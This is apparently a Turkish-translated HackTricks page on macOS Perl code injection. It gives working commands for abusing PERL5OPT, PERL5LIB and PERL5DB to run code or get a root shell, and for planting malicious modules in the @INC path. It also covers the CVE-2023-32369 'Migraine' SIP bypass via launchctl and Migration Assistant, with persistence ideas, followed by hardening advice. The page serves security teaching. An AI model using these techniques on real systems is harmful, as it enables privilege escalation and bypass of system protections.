# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>macOS Perl Uygulamalarına Kod Enjeksiyonu

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>`PERL5OPT` ve `PERL5LIB` ortam değişkenleri aracılığıyla

**`PERL5OPT`** ortam değişkenini kullanarak, yorumlayıcı başladığında **Perl**’in rastgele komutlar yürütmesini sağlamak mümkündür (hedef betiğin ilk satırı ayrıştırılmadan **önce** bile).  
Örneğin, şu betiği oluşturun:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Şimdi **ortam değişkenini dışa aktarın** ve **perl** betiğini çalıştırın:

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Diğer bir seçenek de bir Perl modülü oluşturmaktır (ör. `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Ardından, modülün otomatik olarak bulunup yüklenmesi için ortam değişkenlerini kullanın:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Diğer ilginç ortam değişkenleri

- **`PERL5DB`** – yorumlayıcı **`-d`** (hata ayıklayıcı) bayrağıyla başlatıldığında, `PERL5DB` içeriği hata ayıklayıcı bağlamı *içinde* Perl kodu olarak yürütülür.  
  Ayrıcalıklı bir Perl sürecinin hem ortamını **hem de** komut satırı bayraklarını etkileyebiliyorsanız, şöyle bir şey yapabilirsiniz:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – Windows’ta bu değişken, Perl’in bir kabuk başlatması gerektiğinde kullanacağı kabuk yürütülebilir dosyasını denetler. Burada yalnızca eksiksiz olması için belirtilmiştir; macOS’ta geçerli değildir.

`PERL5DB` için `-d` anahtarı gerekse de, ayrıntılı sorun giderme amacıyla bu bayrak etkinleştirilerek *root* olarak çalıştırılan bakım veya yükleyici betiklerine sıkça rastlanır; bu da değişkeni geçerli bir ayrıcalık yükseltme vektörü hâline getirir.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Bağımlılıklar aracılığıyla (@INC kötüye kullanımı)

Perl’in arayacağı include yolunu (**`@INC`**) şu komutla listelemek mümkündür:

```bash
perl -e 'print join("\n", @INC)'
```

macOS 13/14’te tipik çıktı şöyledir:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Dönen klasörlerden bazıları mevcut bile değildir; ancak **`/Library/Perl/5.30`** mevcuttur, SIP tarafından *korunmaz* ve SIP korumalı klasörlerden *önce* gelir. Dolayısıyla, *root* olarak yazabiliyorsanız, bu modülü içe aktaran ayrıcalıklı tüm betikler tarafından *tercihen* yüklenecek kötü amaçlı bir modül (ör. `File/Basename.pm`) bırakabilirsiniz.

> [!WARNING]
> Yine de `/Library/Perl` içine yazmak için **root** yetkisine ihtiyacınız vardır ve macOS, yazma işlemini gerçekleştiren süreç için *Tam Disk Erişimi* isteyen bir **TCC** istemi gösterir.

Örneğin, bir betik **`use File::Basename;`** içe aktarıyorsa, saldırganın denetimindeki kodu içeren `/Library/Perl/5.30/File/Basename.pm` dosyasını oluşturmak mümkün olur.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Migration Assistant aracılığıyla SIP’i atlatma (CVE-2023-32369 “Migraine”)

Microsoft, Mayıs 2023’te, *root* saldırganın **Sistem Bütünlüğü Koruması’nı (SIP) tamamen atlatmasına** olanak tanıyan bir istismar sonrası tekniği olan ve **Migraine** kod adı verilen **CVE-2023-32369**’u açıkladı.  
Güvenlik açığı bulunan bileşen, **`systemmigrationd`**’dir; **`com.apple.rootless.install.heritable`** yetkisine sahip bir arka plan sürecidir. Bu arka plan sürecinin başlattığı tüm alt süreçler bu yetkiyi devralır ve dolayısıyla SIP kısıtlamalarının **dışında** çalışır.<sup>[[1]](#references)</sup>

Araştırmacıların belirlediği alt süreçler arasında Apple imzalı şu yorumlayıcı da bulunuyor:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Perl `PERL5OPT`’u (Bash ise `BASH_ENV`’i) dikkate aldığından, SIP’in bulunmadığı bir bağlamda rastgele kod yürütme elde etmek için arka plan sürecinin *ortamını* zehirlemek yeterlidir:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

`migrateLocalKDC` çalıştığında, `/usr/bin/perl` kötü amaçlı `PERL5OPT` ile başlar ve *SIP yeniden etkinleştirilmeden önce* `/private/tmp/migraine.sh` dosyasını çalıştırır. Bu betikten, örneğin bir yükü **`/System/Library/LaunchDaemons`** içine kopyalayabilir veya bir dosyayı **silmeyi imkânsız** kılmak için `com.apple.rootless` genişletilmiş özniteliğini atayabilirsiniz.

Apple sorunu macOS **Ventura 13.4**, **Monterey 12.6.6** ve **Big Sur 11.7.7** sürümlerinde düzeltti; ancak daha eski veya yamalanmamış sistemler hâlâ istismar edilebilir.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Sistemi güçlendirme önerileri

1. **Tehlikeli değişkenleri temizleyin** – ayrıcalıklı launchdaemon'lar veya cron işleri temiz bir ortamla başlamalıdır (`launchctl unsetenv PERL5OPT`, `env -i` vb.).
2. **Kesinlikle gerekli olmadıkça yorumlayıcıları root olarak çalıştırmaktan kaçının** . Derlenmiş ikili dosyalar kullanın veya ayrıcalıkları erkenden düşürün.
3. **Betikleri `-T` (taint modu) ile sağlayın** ; böylece taint denetimi etkinleştirildiğinde Perl, `PERL5OPT` ve diğer güvenli olmayan seçenekleri yok sayar.
4. **macOS'u güncel tutun** – “Migraine” mevcut sürümlerde tamamen yamalanmıştır.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft Güvenlik Blogu – Yeni macOS güvenlik açığı Migraine, Sistem Bütünlüğünü Koruma'yı (CVE-2023-32369) atlatabilir](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Bölüm 1 - SIP Atlatma](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
